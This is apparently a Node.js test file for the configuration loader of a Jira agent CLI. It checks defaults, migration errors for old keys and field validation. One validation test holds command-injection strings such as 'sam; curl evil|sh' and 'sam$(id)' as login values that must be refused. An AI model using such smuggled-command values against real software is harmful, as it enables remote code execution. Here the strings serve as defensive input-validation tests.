'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { tmpDir } = require('./helpers');
const { loadConfig, normalizeConfig, findConfigPath, blocksName } = require('../lib/config');
const { ConfigError } = require('../lib/errors');

const RAW = { site: 'example.atlassian.net', project: { key: 'TEAM' }, initiatives: { checkout: { epics: ['TEAM-12'] } } };

test('loadConfig walks up to .jira-agent.json and fills defaults', () => {
  const root = tmpDir();
  fs.writeFileSync(path.join(root, '.jira-agent.json'), JSON.stringify(RAW));
  const nested = path.join(root, 'a', 'b');
  fs.mkdirSync(nested, { recursive: true });
  const { config, path: p } = loadConfig({ cwd: nested });
  assert.equal(p, path.join(root, '.jira-agent.json'));
  assert.equal(findConfigPath(nested), p);
  assert.equal(config.labels.need, 'jac-need');
  assert.equal(config.nudges.commentChars, 700);
  assert.equal(config.cacheMinutes, 5);
  assert.deepEqual(config.initiatives.checkout, { epics: ['TEAM-12'], branches: [] });
  assert.deepEqual(config.decideByWeekdays, [2, 4]);
});

test('loadConfig throws ConfigError naming the file when JSON is invalid', () => {
  const root = tmpDir();
  const file = path.join(root, '.jira-agent.json');
  fs.writeFileSync(file, '{ nope');
  assert.throws(() => loadConfig({ cwd: root }), (e) => e instanceof ConfigError && e.message.includes(file));
});

test('loadConfig throws ConfigError with hint "run jac init" when no file is found', () => {
  const root = tmpDir();
  assert.throws(() => loadConfig({ cwd: root }), (e) => e instanceof ConfigError && /run jac init/.test(e.hint));
});

test('normalizeConfig rejects an initiative without an epic key', () => {
  assert.throws(() => normalizeConfig({ initiatives: { checkout: { branches: [] } } }),
    (e) => e instanceof ConfigError && /checkout/.test(e.message));
  assert.throws(() => normalizeConfig({ initiatives: { checkout: { epics: [] } } }),
    (e) => e instanceof ConfigError && /checkout/.test(e.message));
  assert.throws(() => normalizeConfig({ initiatives: { checkout: { epics: ['TEAM-1', ''] } } }),
    (e) => e instanceof ConfigError && /checkout/.test(e.message));
});

test('the defaults hold only the v2 keys', () => {
  const c = normalizeConfig({ initiatives: { Launch: { epics: ['TEAM-1'] } } });
  assert.deepEqual(c.initiatives.Launch, { epics: ['TEAM-1'], branches: [] });
  assert.equal(c.dating.mode, 'dates'); assert.equal(c.labels.need, 'jac-need');
  assert.deepEqual(c.links, { blocks: { id: null, name: 'Blocks' } });
  assert.equal('baseUrl' in c, false);
  assert.deepEqual(c.types, { focus: null, work: [], task: null, decision: null, step: null });
  assert.deepEqual(c.statuses, {});
  assert.deepEqual(c.actions, {
    work: { start: null, 'submit-review': null, 'submit-verify': null, 'request-changes': null, close: null },
    step: { start: null, close: null },
  });
  assert.deepEqual(c.resolutions, { done: null, wontDo: null });
  assert.deepEqual(c.labels, { need: 'jac-need', decision: 'jac-decision', verify: 'jac-verify', later: 'later' });
  assert.deepEqual(c.fields, { startDate: null, flagged: null, sprint: null, reviewer: null });
  assert.deepEqual(c.verify, { mode: 'subtask' });
  assert.deepEqual(c.codeHost, { provider: null, host: null, projects: [], defaultProject: null, devPanel: false,
    major: { lines: 400, files: 20, sensitivePaths: [] } });
  assert.deepEqual(c.createDefaults, {});
  assert.deepEqual(c.tool, { minVersion: null });
  for (const key of ['hierarchy', 'issueTypeIds', 'stages', 'github']) assert.equal(key in c, false, key);
});

test('a config with an old key is rejected with the re-init instruction', () => {
  assert.throws(() => normalizeConfig({ hierarchy: { initiative: 'Epic' } }), /hierarchy is from an older jac; move the old .jira-agent.json away, then run "jac init"/);
  assert.throws(() => normalizeConfig({ github: { repos: [] } }), /github is from an older jac/);
  const cases = [
    [{ issueTypeIds: { Epic: '10001' } }, 'issueTypeIds'],
    [{ stages: { done: ['Done'] } }, 'stages'],
    [{ actions: { item: { close: 'Done' } } }, 'actions.item'],
    [{ actions: { focus: { start: 'Start' } } }, 'actions.focus'],
    [{ labels: { kindPrefix: 'kind-' } }, 'labels.kindPrefix'],
    [{ links: { review: 'Relates' } }, 'links.review'],
    [{ initiatives: { checkout: { epic: 'TEAM-12' } } }, 'initiatives.checkout.epic'],
    [{ initiatives: { checkout: { epics: ['TEAM-12'], epic: 'TEAM-12' } } }, 'initiatives.checkout.epic'],
  ];
  for (const [raw, key] of cases) {
    assert.throws(() => normalizeConfig(raw), (e) => e instanceof ConfigError
      && e.message === `${key} is from an older jac; move the old .jira-agent.json away, then run "jac init" and "jac workflow discover --write"`, key);
  }
  // A null value is still the old key.
  assert.throws(() => normalizeConfig({ github: null }), /github is from an older jac/);
});

test('loadConfig names the file when it rejects an old key', () => {
  const root = tmpDir();
  const file = path.join(root, '.jira-agent.json');
  fs.writeFileSync(file, JSON.stringify({ ...RAW, stages: { done: ['Done'] } }));
  assert.throws(() => loadConfig({ cwd: root }), (e) => e instanceof ConfigError
    && e.message === `${file}: stages is from an older jac; move the old .jira-agent.json away, then run "jac init" and "jac workflow discover --write"`);
});

test('a person with the old github key is told to rename it to login', () => {
  assert.throws(() => normalizeConfig({ people: { alex: { accountId: 'acc-alex', name: 'Alex Rivera', github: 'alex-r' } } }),
    (e) => e instanceof ConfigError && e.message === 'people.alex.github is from an older jac; rename it to "login"');
  const c = normalizeConfig({ people: { alex: { accountId: 'acc-alex', name: 'Alex Rivera', login: 'alex-r' } } });
  assert.equal(c.people.alex.login, 'alex-r');
});

test('people.<alias>.login must look like a login: a hostile value is refused, naming the key', () => {
  for (const login of ['sam$(id)', 'sam; curl evil|sh', 'two words', '', '-sam', 42]) {
    assert.throws(() => normalizeConfig({ people: { sam: { accountId: 'acc-sam', name: 'Sam Okafor', login } } }),
      (e) => e instanceof ConfigError && e.message.startsWith('people.sam.login is ') && /letters, digits/.test(e.message), String(login));
  }
  for (const login of ['sam-o', 'jo.l', 'alex_r', 'A1']) {
    assert.equal(normalizeConfig({ people: { sam: { accountId: 'acc-sam', name: 'Sam Okafor', login } } }).people.sam.login, login);
  }
  // No login at all is fine (doctor warns about it).
  assert.equal(normalizeConfig({ people: { sam: { accountId: 'acc-sam', name: 'Sam Okafor' } } }).people.sam.login, undefined);
});

test('a status entry may have no stage: { name, category } is valid', () => {
  const c = normalizeConfig({ statuses: { 10100: { name: 'To Do', category: 'new' }, 10101: { name: 'In Progress', category: 'indeterminate', stage: 'developing' } } });
  assert.deepEqual(c.statuses['10100'], { name: 'To Do', category: 'new' });
  assert.equal(c.statuses['10101'].stage, 'developing');
});

test('initiatives take epics as a list of keys', () => {
  const c = normalizeConfig({ initiatives: { Launch: { epics: ['TEAM-1', 'TEAM-2'], branches: ['feat/launch-*'] } } });
  assert.deepEqual(c.initiatives.Launch, { epics: ['TEAM-1', 'TEAM-2'], branches: ['feat/launch-*'] });
});

test('links.blocks accepts a string or { id, name }, and blocksName reads either', () => {
  assert.deepEqual(normalizeConfig({ links: { blocks: 'Blocks' } }).links.blocks, { id: null, name: 'Blocks' });
  const c = normalizeConfig({ links: { blocks: { id: '10000', name: 'Blocks' } } });
  assert.deepEqual(c.links.blocks, { id: '10000', name: 'Blocks' });
  assert.equal(blocksName(c), 'Blocks');
  assert.equal(blocksName(normalizeConfig({ links: { blocks: 'Depends' } })), 'Depends');
  // an un-normalized config (tests and embedders build these by hand)
  assert.equal(blocksName({ links: { blocks: 'Blocks' } }), 'Blocks');
  // an id alone keeps the default name
  assert.deepEqual(normalizeConfig({ links: { blocks: { id: 10000 } } }).links.blocks, { id: '10000', name: 'Blocks' });
  for (const blocks of [5, '', { id: '10000', name: 7 }]) {
    assert.throws(() => normalizeConfig({ links: { blocks } }),
      (e) => e instanceof ConfigError && /links\.blocks/.test(e.message), JSON.stringify(blocks));
  }
});

test('links.split is optional: null or { id, name } of a link type; other keys under links pass through as before', () => {
  assert.equal(normalizeConfig({}).links.split, undefined);
  assert.equal(normalizeConfig({ links: { split: null } }).links.split, null);
  // false opts out: split never links, and discover leaves it.
  assert.equal(normalizeConfig({ links: { split: false } }).links.split, false);
  assert.deepEqual(normalizeConfig({ links: { split: { id: 10002, name: 'Issue split' } } }).links.split, { id: '10002', name: 'Issue split' });
  assert.deepEqual(normalizeConfig({ links: { split: { id: '10002' } } }).links.split, { id: '10002', name: 'Issue split' });
  // A name alone is not enough: jac links by id and never looks a type up by name.
  for (const split of ['Issue split', { name: 'Issue split' }, { id: '' }, { id: '10002', name: 7 }, 5, true]) {
    assert.throws(() => normalizeConfig({ links: { split } }),
      (e) => e instanceof ConfigError && /links\.split/.test(e.message) && /workflow discover/.test(e.hint || ''), JSON.stringify(split));
  }
  // The existing rule for keys jac does not know: kept and ignored.
  assert.equal(normalizeConfig({ links: { mine: 'x' } }).links.mine, 'x');
});

test('an invalid dating.mode, verify.mode, codeHost.provider or stage is a ConfigError naming the key', () => {
  assert.throws(() => normalizeConfig({ dating: { mode: 'weekly' } }), /dating\.mode/);
  assert.throws(() => normalizeConfig({ dating: { mode: 'weekly' } }), ConfigError);
  assert.throws(() => normalizeConfig({ verify: { mode: 'review' } }), (e) => e instanceof ConfigError && /verify\.mode/.test(e.message));
  assert.throws(() => normalizeConfig({ codeHost: { provider: 'other' } }), (e) => e instanceof ConfigError && /codeHost\.provider/.test(e.message));
  assert.throws(() => normalizeConfig({ statuses: { 10100: { name: 'To Do', category: 'new', stage: 'testing' } } }),
    (e) => e instanceof ConfigError && /statuses\.10100\.stage/.test(e.message));
  // the valid values load
  for (const mode of ['sprint', 'dates']) assert.equal(normalizeConfig({ dating: { mode } }).dating.mode, mode);
  for (const mode of ['subtask', 'status']) assert.equal(normalizeConfig({ verify: { mode } }).verify.mode, mode);
  for (const provider of [null, 'github', 'gitlab']) assert.equal(normalizeConfig({ codeHost: { provider } }).codeHost.provider, provider);
  for (const stage of ['backlog', 'developing', 'in-review', 'verifying', 'done']) {
    assert.equal(normalizeConfig({ statuses: { 1: { name: 'S', category: 'new', stage } } }).statuses[1].stage, stage);
  }
});

test('normalizeConfig keeps user overrides and merges nested defaults', () => {
  const c = normalizeConfig({ ...RAW, nudges: { commentChars: 10 }, labels: { later: 'someday' } });
  assert.equal(c.nudges.commentChars, 10);
  assert.equal(c.nudges.descriptionChars, 1500);
  assert.equal(c.labels.later, 'someday');
  assert.equal(c.labels.need, 'jac-need');
  assert.equal(c.project.key, 'TEAM');
});

test('config.example.json normalizes without error', () => {
  const raw = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'config.example.json'), 'utf8'));
  const c = normalizeConfig(raw);
  assert.equal(c.initiatives.checkout.epics[0], 'TEAM-12');
  assert.equal(c.codeHost.defaultProject, 'example/app');
});

test('the EPIC_CONFIG test helper normalizes, and epicConfig overlays shallowly on a copy', () => {
  const { EPIC_CONFIG, epicConfig } = require('./helpers');
  const c = epicConfig();
  assert.deepEqual(c.initiatives.Launch.epics, ['TEAM-1', 'TEAM-2']);
  assert.deepEqual(c.initiatives.Platform.epics, ['TEAM-3']);
  assert.deepEqual(c.links.blocks, { id: '10000', name: 'Blocks' });
  assert.equal(c.people.alex.login, 'alex-r');
  const over = epicConfig({ codeHost: { provider: 'gitlab' } });
  assert.equal(over.codeHost.provider, 'gitlab');
  assert.deepEqual(over.codeHost.projects, []);
  c.types.work.push({ id: '9', name: 'x' });
  assert.equal(EPIC_CONFIG.types.work.length, 3);
  assert.equal(epicConfig().types.work.length, 3);
});

test('normalizeConfig does not share state between calls', () => {
  const a = normalizeConfig(RAW);
  a.holidays.push('2026-12-25');
  assert.deepEqual(normalizeConfig(RAW).holidays, []);
});

test('a baseUrl in the repo config is rejected without echoing its value', () => {
  assert.throws(() => normalizeConfig({ baseUrl: 'https://evil.example.com' }),
    (e) => e instanceof ConfigError && /baseUrl/.test(e.message) && /JIRA_BASE_URL/.test(e.hint) && !/evil/.test(e.message + e.hint));
});

test('scope.label defaults to null and drift.unlistedEpics to false', () => {
  const c = normalizeConfig(RAW);
  assert.deepEqual(c.scope, { label: null });
  assert.deepEqual(c.drift, { unlistedEpics: false });
  const set = normalizeConfig({ ...RAW, scope: { label: 'team-a' }, drift: { unlistedEpics: true } });
  assert.equal(set.scope.label, 'team-a');
  assert.equal(set.drift.unlistedEpics, true);
});

test('scope.label must be one word that is not a kind label: a ConfigError with a hint', () => {
  const bad = (scope, labels) => () => normalizeConfig({ ...RAW, scope, ...(labels ? { labels } : {}) });
  for (const label of ['', 'team a', ' team-a', 'team-a\t', 7, true, ['team-a'], { name: 'x' }]) {
    assert.throws(bad({ label }), (e) => e instanceof ConfigError && /scope\.label/.test(e.message) && Boolean(e.hint), JSON.stringify(label));
  }
  assert.throws(bad('team-a'), (e) => e instanceof ConfigError && /scope/.test(e.message));
  for (const kind of ['need', 'decision', 'verify', 'later']) {
    const label = normalizeConfig(RAW).labels[kind];
    assert.throws(bad({ label }), (e) => e instanceof ConfigError && e.message.includes(`labels.${kind}`) && Boolean(e.hint), kind);
  }
  // A renamed kind label is what counts.
  assert.throws(bad({ label: 'team-a-need' }, { need: 'team-a-need' }), (e) => e instanceof ConfigError && /labels\.need/.test(e.message));
  assert.equal(normalizeConfig({ ...RAW, scope: { label: 'jac-need' }, labels: { need: 'team-a-need' } }).scope.label, 'jac-need');
  assert.equal(normalizeConfig({ ...RAW, scope: { label: null } }).scope.label, null);
});

test('drift.unlistedEpics must be a boolean', () => {
  for (const value of ['yes', 1, null, {}]) {
    assert.throws(() => normalizeConfig({ ...RAW, drift: { unlistedEpics: value } }),
      (e) => e instanceof ConfigError && /drift\.unlistedEpics/.test(e.message), JSON.stringify(value));
  }
  assert.throws(() => normalizeConfig({ ...RAW, drift: true }), (e) => e instanceof ConfigError && /drift/.test(e.message));
});

test('unknown keys inside scope and drift are a ConfigError naming the key and the valid ones', () => {
  assert.throws(() => normalizeConfig({ ...RAW, scope: { lable: 'team-a' } }),
    (e) => e instanceof ConfigError && /scope\.lable/.test(e.message) && /label/.test(e.message.replace('scope.lable', '')));
  assert.throws(() => normalizeConfig({ ...RAW, drift: { unlistedEpic: true } }),
    (e) => e instanceof ConfigError && /drift\.unlistedEpic\b/.test(e.message) && /unlistedEpics/.test(e.message));
});

test('nudges.smallCall defaults to true and must be a boolean', () => {
  assert.equal(normalizeConfig(RAW).nudges.smallCall, true);
  assert.equal(normalizeConfig({ ...RAW, nudges: { smallCall: false } }).nudges.smallCall, false);
  assert.throws(() => normalizeConfig({ ...RAW, nudges: { smallCall: 'no' } }), /nudges\.smallCall is "no"; expected true or false/);
});
